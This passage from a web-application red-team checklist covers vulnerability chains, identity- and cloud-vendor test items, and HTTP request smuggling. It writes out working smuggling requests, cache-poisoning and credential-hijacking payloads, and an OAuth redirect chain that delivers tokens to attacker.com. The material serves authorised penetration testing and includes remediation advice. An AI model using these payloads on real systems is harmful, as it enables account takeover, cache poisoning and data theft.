- [ ] IDOR in profile (High)

**Chain:**
```
Step 1: Request /api/user/123/profile.css → profile JSON (IDOR), cache stores
Step 2: Enumerate 1..1,000,000 → cache fills with PII
Step 3: Read cached PII without auth
```
**Combined:** Mass PII exfiltration.  
**Business impact:** GDPR breach, fines, notification costs.

### Chain J — Open Redirect + OAuth + Token Leak
- [ ] Open redirect on provider (Medium)
- [ ] OAuth redirect_uri allows provider redirect (High)
- [ ] Token in URL fragment leaked via third-party script (Medium)

**Chain:**
```
Step 1: /authorize?redirect_uri=https://provider.com/redirect?url=https://attacker.com
Step 2: Provider validates (matches provider.com) → redirects to open redirect → attacker.com
Step 3: Code/token lands on attacker.com
Step 4: Exchange/use token → ATO
```
**Combined:** ATO at scale.  
**Business impact:** Mass account takeover via phishing.

### Combined Impact Matrix
| Chain | Component Findings | Combined Severity | Business Impact |
|---|---|---|---|
| A | Enum + Reset + IDOR + MassAssign | Critical | Admin takeover |
| B | OAuth + JWT + CI/CD | Critical | Supply chain |
| C | Smuggling + Cache + XSS | Critical | Mass ATO |
| D | SSRF + IMDSv1 + IAM + S3 | Critical | Cloud + PII breach |
| E | IDOR + Race + Logic | Critical | Financial fraud |
| F | Pre-ATO + Reset + MFA | Critical | Persistent ATO |
| G | OpenRedirect + jku | Critical | Auth bypass |
| H | SSTI + Container + K8s | Critical | Infra takeover |
| I | CacheDeception + IDOR | Critical | Mass PII |
| J | OpenRedirect + OAuth | Critical | ATO at scale |

**Key insight:** Individual findings rated Low/Medium become Critical when chained. Reports must include an **Attack Narrative** section documenting chains — this drives remediation prioritization and executive buy-in.

---

## Part 4 — Vendor Deep Dives

### 4.1 Okta
- [ ] Org URL enumeration (`https://<org>.okta.com`)
- [ ] `/api/v1/authn` username enumeration (response differences)
- [ ] MFA bypass (Okta Verify push fatigue; 50 pushes)
- [ ] OAuth app redirect_uri bypass (wildcard, subdomain, path)
- [ ] SAML XSW (SAML Raider)
- [ ] Admin console exposure (`/admin/`)
- [ ] API token leakage (`.okta.com/api/v1/...` in JS, git)
- [ ] SCIM provisioning flaws (user/group sync)
- [ ] Password policy bypass (Okta policy vs app policy)
- [ ] Session cookie scope (`DT` cookie; domain)

### 4.2 Auth0
- [ ] `/authorize` redirect_uri bypass (wildcard, subdomain, path, `null`)
- [ ] `/oauth/token` code reuse
- [ ] Management API token leakage (`.auth0.com/api/v2/...`)
- [ ] Rules/Actions misconfiguration (secrets in code)
- [ ] Connection enumeration (social/enterprise; `/usernamepassword/login`)
- [ ] Custom domain cookie scope
- [ ] MFA bypass (Guardian push fatigue; recovery code)
- [ ] Passwordless flaws (email/SMS OTP brute-force)
- [ ] Logout invalidation (`/v2/logout`; `federated` param)

### 4.3 Keycloak
- [ ] Admin console (`/auth/admin/`) default creds (`admin:admin`)
- [ ] Realm enumeration (`/auth/realms/<realm>`)
- [ ] Client secret exposure (JS, mobile)
- [ ] redirect_uri wildcard (`*` in client config)
- [ ] SAML XSW
- [ ] Token exchange flaws (impersonation, `token-exchange` grant)
- [ ] CVE-2023-6134 (path traversal)
- [ ] CVE-2024-1132 (path traversal)
- [ ] Account console IDOR (`/auth/realms/<realm>/account/`)
- [ ] UMA (User-Managed Access) policy bypass

### 4.4 Azure AD (Entra ID)
- [ ] Tenant enumeration (`common` vs `organizations` vs `consumers`; `login.microsoftonline.com/<tenant>/oauth2/authorize`)
- [ ] `/common/oauth2/authorize` redirect_uri bypass
- [ ] Consent phishing (illicit consent grant; `prompt=consent`)
- [ ] Service principal credential leakage (`.azure.com`, git)
- [ ] Conditional Access bypass (legacy auth; IMAP/SMTP)
- [ ] PIM misconfiguration (eligible vs active assignments)
- [ ] B2B guest invitation abuse (`/invitations`)
- [ ] Token protection (CAE; token theft detection)
- [ ] Device code flow phishing (`devicecode` grant)

### 4.5 AWS IAM
- [ ] `iam:PassRole` + `ec2:RunInstances` privesc
- [ ] `iam:CreatePolicyVersion` privesc (`--set-as-default`)
- [ ] `iam:AttachUserPolicy` self-escalation (`AdministratorAccess`)
- [ ] `sts:AssumeRole` cross-account trust abuse (`Principal: "*"`)
- [ ] IMDSv1 → creds (SSRF)
- [ ] Access key in GitHub → `aws sts get-caller-identity`
- [ ] S3 bucket policy `Principal: "*"` (public)
- [ ] Lambda env var secrets
- [ ] CloudTrail disabled (detection bypass)

### 4.6 GCP
- [ ] Service account key leakage (JSON in git)
- [ ] `iam.serviceAccounts.actAs` privesc
- [ ] `setIamPolicy` self-escalation
- [ ] Metadata server (`metadata.google.internal`; `Metadata-Flavor: Google`)
- [ ] GCS bucket public (`storage.googleapis.com/<bucket>`)
- [ ] Cloud Functions unauthenticated (`allUsers` invoker)
- [ ] Workload Identity misconfiguration

### 4.7 Azure
- [ ] Managed Identity token theft (IMDS `169.254.169.254/metadata/identity/oauth2/token`)
- [ ] `Microsoft.ManagedIdentity/userAssignedIdentities/assign/action` privesc
- [ ] Storage account public blob (`*.blob.core.windows.net`)
- [ ] Key Vault access policy misconfiguration
- [ ] App Service env var leakage (`/api/settings`)
- [ ] Function App unauthenticated (`authLevel: anonymous`)

---

## Part 5 — PCAP-Level Smuggling Examples

### 5.1 CL.TE (Front-end uses CL, Back-end uses TE)
```
POST / HTTP/1.1\r\n
Host: vulnerable.com\r\n
Content-Length: 13\r\n
Transfer-Encoding: chunked\r\n
\r\n
0\r\n
\r\n
SMUGGLED
```
- **Front-end (CL=13):** reads `0\r\n\r\nSMUGGLED` (13 bytes) → forwards all
- **Back-end (TE):** reads `0\r\n\r\n` = end; `SMUGGLED` = next request prefix
- [ ] Confirmed via timing (back-end waits for next chunk ~5s)

### 5.2 TE.CL (Front-end uses TE, Back-end uses CL)
```
POST / HTTP/1.1\r\n
Host: vulnerable.com\r\n
Content-Length: 3\r\n
Transfer-Encoding: chunked\r\n
\r\n
8\r\n
SMUGGLED\r\n
0\r\n
\r\n
```
- **Front-end (TE):** reads chunked body: `8\r\nSMUGGLED\r\n0\r\n\r\n` = full
- **Back-end (CL=3):** reads `8\r\n`; `SMUGGLED\r\n0\r\n\r\n` remains
- [ ] Confirmed via smuggled request (`GET /404`)

### 5.3 TE.TE (Obfuscated duplicate TE)
```
POST / HTTP/1.1\r\n
Host: vulnerable.com\r\n
Content-Length: 4\r\n
Transfer-Encoding: chunked\r\n
Transfer-encoding: x\r\n
\r\n
5c\r\n
GPOST / HTTP/1.1\r\n
Content-Length: 15\r\n
\r\n
x=1\r\n
0\r\n
\r\n
```
- **Front-end:** processes first `Transfer-Encoding: chunked`
- **Back-end:** ignores second `Transfer-encoding: x` (lowercase) → uses CL
- [ ] Confirmed via smuggled `GPOST`

### 5.4 H2.CL (HTTP/2 → HTTP/1.1 downgrade)
```
HTTP/2 frame:
:method: POST
:path: /
:authority: vulnerable.com
content-length: 0
transfer-encoding: chunked

Body: SMUGGLED
```
- Front-end converts to HTTP/1.1 with both CL and TE
- [ ] Confirmed via smuggled request

### 5.5 H2.TE (HTTP/2 `transfer-encoding`)
```
HTTP/2 frame:
:method: POST
:path: /
:authority: vulnerable.com
transfer-encoding: chunked

Body: 0\r\n\r\nSMUGGLED
```
- Note: HTTP/2 RFC forbids TE, but some front-ends pass it through
- [ ] Confirmed via smuggled request

### 5.6 Client-Side Desync (CSD)
```javascript
fetch('https://vulnerable.com/', {
  method: 'POST',
  body: 'GET /admin HTTP/1.1\r\nHost: vulnerable.com\r\n\r\n',
  headers: {'Content-Length': '0'},
  mode: 'no-cors'
});
```
- [ ] Confirmed via browser connection reuse

### 5.7 Detection Techniques
- [ ] **Timing-based:** `POST / CL:4, TE:chunked, 1\r\nA\r\nX` — CL.TE waits (~5s); TE.CL responds immediately
- [ ] **Differential response:** `POST / CL:6, TE:chunked, 0\r\n\r\nX` — CL.TE leaves `X` in buffer; TE.CL reads 6 bytes
- [ ] **Smuggled request:** `POST / CL:64, TE:chunked, 0\r\n\r\nGET /404 HTTP/1.1\r\nHost: ...\r\nX-Ignore: X` — send twice; second gets 404
- [ ] **Tool:** `python3 smuggler.py -u https://target.com -t 10`
- [ ] **Tool:** Burp HTTP Request Smuggler extension (right-click → "Smuggle probe")
- [ ] **Tool:** `python3 h2cSmuggler.py -u https://target.com -t 10`

### 5.8 Exploitation Scenarios
- [ ] **Bypass front-end access controls:**
```
POST / HTTP/1.1
Host: vulnerable.com
Content-Length: 116
Transfer-Encoding: chunked

0

GET /admin HTTP/1.1
Host: vulnerable.com
Content-Length: 10

x=
```
- [ ] **Cache poisoning:**
```
POST / HTTP/1.1
Host: vulnerable.com
Content-Length: 150
Transfer-Encoding: chunked

0

GET /static/app.js HTTP/1.1
Host: vulnerable.com
Content-Length: 50

HTTP/1.1 200 OK
Content-Type: application/javascript
Content-Length: 50

alert(document.cookie)
```
- [ ] **Credential hijacking:**
```
POST / HTTP/1.1
Host: vulnerable.com
Content-Length: 200
Transfer-Encoding: chunked

0

POST /login HTTP/1.1
Host: vulnerable.com
Content-Length: 100

username=attacker&password=attacker&next=
```
- [ ] **WAF bypass:** benign POST; malicious smuggled GET (`GET /admin?x=<script>alert(1)</script>`)

### 5.9 Remediation
- **Front-end:** reject both CL+TE; reject multiple CL; normalize TE; use HTTP/2 end-to-end; disable connection reuse (or use HTTP/2 to back-end).
- **Back-end:** reject ambiguous; same parser as front-end; patch CVEs (CVE-2023-25690 Apache).
- **General:** WAF with smuggling detection; network segmentation; monitor timeouts/400s.

---

## Appendix A — Tool Map

| Phase | Tools |
|---|---|
| Recon | amass, subfinder, assetfinder, dnsx, massdns, alterx, httpx, naabu, nmap, asnmap, Shodan, Censys, FOFA, SecurityTrails, favfreak, testssl.sh |
| Enumeration | ffuf, feroxbuster, gobuster, dirsearch, Arjun, ParamSpider, x8, katana, gau, waybackurls |
| Proxy | Burp Suite Pro, ZAP, Caido |
| Scanning | nuclei, nikto, wpscan, droopescan, wafw00f, sslyze |
| Injection | sqlmap, commix, tplmap, ysoserial, PHPGGC, ysoserial.net, NoSQLMap |
| XSS | XSStrike, Dalfox, XSS Hunter, DOM Invader |
| SSRF/OAST | interactsh, Burp Collaborator, SSRFmap, Gopherus |
| API | Postman, Kiterunner, graphql-cop, clairvoyance, InQL, grpcurl |
| Cloud | Pacu, enumerate-iam, CloudFox, ScoutSuite, s3scanner, kube-hunter, kube-bench, Peirates |
| Secrets | trufflehog, gitleaks |
| SCA | npm audit, OWASP Dependency-Check, Snyk, Trivy |
| Smuggling | smuggler, HTTP Request Smuggler, h2cSmuggler |
| Race | Turbo Intruder |
| JS | LinkFinder, xnLinkFinder, JSleak, sourcemapper |
| JWT | jwt_tool, hashcat, JWT Editor |
| SAML | SAML Raider |
| Mobile | apktool, Frida, MobSF |
| Reporting | Dradis, PlexTrac, Obsidian |

---

## Appendix B — Critical Notes

1. **Business logic** always manual — automation cannot cover it.
2. **Chained findings** must be documented as chains, not isolated.
3. **Scope discipline** — document accidental out-of-scope hits.
4. **Data minimization** — delete PII immediately after reporting.
5. **Retest mandatory** — remediation validation before closure.
6. **Critical findings** → immediate notification (≤1h).
7. **Evidence chain of custody** — maintain integrity.
8. **Legal compliance** — CFAA, GDPR, NIS2, DORA.
9. **Respect rate limits** — DoS out of scope unless explicit.
10. **Document everything** — requests, responses, timestamps, screenshots.

---

## Appendix C — Executive One-Pager

**Engagement:** Web Application Red Team  
**Period:** [dates]  
**Scope:** [asset count, environments]

### Key Numbers
- Findings: [Critical / High / Medium / Low / Info]
- Chained attack paths: [count]
- Mean time to detect (MTTD): [value]
- Mean time to respond (MTTR): [value]

### Top 3 Business Risks
1. **[Chain X]** — [business impact] — [remediation owner]
2. **[Chain Y]** — [business impact] — [remediation owner]
3. **[Chain Z]** — [business impact] — [remediation owner]

### Remediation Roadmap
- **0–7 days:** [Critical fixes]
- **7–30 days:** [High fixes]
- **30–90 days:** [Medium fixes + architectural changes]

### Sign-off
- Tester: __________ Date: ______
- Client: __________ Date: ______

---

**End of Master Checklist.**

> **Export tips:**
> - PDF: `pandoc redteam-checklist.md -o redteam-checklist.pdf --toc`
> - HTML: `pandoc redteam-checklist.md -o redteam-checklist.html --toc --standalone`
> - Obsidian/Notion: import directly; checkboxes are interactive.
> - CSV: convert checkboxes with `grep "^- \[ \]"` for task lists.